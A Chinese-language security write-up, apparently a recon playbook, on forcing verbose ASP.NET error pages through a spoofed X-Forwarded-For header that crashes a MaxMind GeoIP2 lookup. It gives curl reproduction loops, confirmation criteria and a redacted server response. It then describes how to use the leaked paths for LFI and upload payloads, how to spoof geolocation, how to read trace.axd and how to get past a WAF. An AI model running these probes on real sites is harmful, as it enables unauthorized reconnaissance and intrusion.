# ASP.NET + MaxMind GeoIP2：X-Forwarded-For 触发未捕获异常 → verbose 500 详细错误页

## 机理

```
请求 → IIS/Azure App Service → Global.asax  Application_BeginRequest
                                       └─ geoIpDb.Country(ClientIpFromXFF)   ← 直接取 X-Forwarded-For
                                             └─ 私网/未收录 IP → MaxMind.GeoIP2.Exceptions.AddressNotFoundException
                                                   └─ 未 catch + customErrors=Off
                                                         └─ HTTP 500，完整 ASP.NET 详细错误页
```

两个缺陷叠加，缺一不成：
1. `customErrors mode="Off"`（生产环境误配），且未注册自定义错误页 / Global_Error 兜底；
2. 最早请求入口无条件信任 `X-Forwarded-For` 并对其做 GeoIP 查询，异常未捕获。

## 复现（全程零凭据，只读 GET）

```bash
T=https://<TARGET_HOST>

# 0) 指纹：确认是 ASP.NET / IIS10（Azure App Service）
curl -sk --noproxy '*' -D - -o /dev/null "$T/"

# 1) 正控：私网 XFF 逼出 GeoIP 异常
curl -sk --noproxy '*' -D - -o xff_priv.html -H 'X-Forwarded-For: 10.0.0.1' "$T/"
grep -nE 'is not in the database|AddressNotFoundException|customErrors mode=|Global\.asax\.cs:line' xff_priv.html

# 2) 负控 A：GeoIP 库内地址
curl -sk --noproxy '*' -o xff_pub.html -w '%{http_code} %{size_download}\n' -H 'X-Forwarded-For: 8.8.8.8' "$T/"

# 3) 负控 B：不带该头
curl -sk --noproxy '*' -o nohdr.html -w '%{http_code} %{size_download}\n' "$T/"

# 4) 多候选（不同实现只对部分私网抛）
for ip in 10.0.0.1 127.0.0.1 192.168.1.1 172.16.0.1 ::1 0.0.0.0; do
  printf '%-12s ' "$ip"
  curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' -H "X-Forwarded-For: $ip" "$T/"
done

# 5) 同批收 ASP.NET 诊断面
curl -sk --noproxy '*' -o tr.html -w '%{http_code} %{size_download}\n' "$T/trace.axd"
```

## 判据（必须同时满足）

| 条件 | 期望 |
|---|---|
| 私网/未收录 XFF | 500，正文 `<title>The address <IP> is not in the database.</title>` |
| 异常类型 | `MaxMind.GeoIP2.Exceptions.AddressNotFoundException`（或同类 GeoIP 库异常） |
| 堆栈 | 含应用命名空间类名 + **源码绝对路径与行号**（如 `C:\Repo\<Repo>\<Proj>\<Proj>\Global.asax.cs:line 68`，`Global.Application_BeginRequest`） |
| 页面自述 | `customErrors mode="Off"` / `Show detailed error messages` 之类提示 |
| 公网 IP XFF 与无头 | 200 + 正常首页（尺寸与内容一致），证明 500 只由 XFF 决定 |
| `/trace.axd` | 403 `Trace Error`（localOnly），或 200 且含 `Application Trace`（则直接拿全量请求/服务器变量） |

## 本次实测回显（脱敏保留技术字段）

```
GET / HTTP/1.1
Host: <TARGET_HOST>
X-Forwarded-For: 10.0.0.1
→ HTTP/1.1 500 Internal Server Error   Content-Length: 6661
  <title>The address 10.0.0.1 is not in the database.</title>
  Exception Details: MaxMind.GeoIP2.Exceptions.AddressNotFoundException: ...
     at MaxMind.GeoIP2.DatabaseReader.Country(IPAddress ipAddress)
     at <App>.Global.Application_BeginRequest(Object sender, EventArgs e)
        in C:\Repo\<Repo>\<Proj>\<Proj>\Global.asax.cs:line 68

GET / HTTP/1.1  +  X-Forwarded-For: 8.8.8.8
→ HTTP/1.1 200 OK   Content-Length: 37919   （正常营销页）

GET /trace.axd
→ HTTP/1.1 403   <title>Trace Error</title>   （trace localOnly=true）
```

## 收益与延伸

1. **源码绝对路径 + 程序集/类名 + 行号**：直接给出部署目录结构、项目/解决方案命名、入口方法，为后续文件上传落点、LFI 路径、反序列化/配置读取的字典与 payload 构造提供确定输入。
2. **地域判定可伪造的证据**：服务端用客户端可控头做 GeoIP → 换不同国家的 XFF 做差分，观察首页/语言/白标/风控分支切换；可做 cloaking 取证，也可尝试伪造敏感来源（私网/管理员所在国）撬开差异化分支。
3. **框架指纹**：堆栈里的 `MaxMind.GeoIP2`、`System.Web` 版本、.NET 版本可直接记入资产指纹。
4. 若 `/trace.axd` 或 `/elmah.axd` 同批可读，价值比本漏洞高一个量级，优先拿。

## 排除项 / 常见误判

- 统一错误页或 200：`customErrors=RemoteOnly/On`，本路线不通（RemoteOnly 时只有本机回环可见，远程看不到）。
- 500 但异常类型不同：仍是 verbose 泄露，只是触发点换成别的未捕获异常，同样收录，但机理描述需改。
- 固定长度 403/302 HTML 且无源站头：前置 WAF/CDN 拦截，换 `--path-as-is`、改 POST、或钉源站 IP 再试。
- 本地代理/fake-ip 造成的假 500：必须 `--noproxy '*'`（Python 用 `requests.Session().trust_env=False`），并保留「无头 / 公网 XFF / 私网 XFF」三态对照数据。
- 限速：单站 1–2 req/s 足够，避免把应用打挂造成后续误判。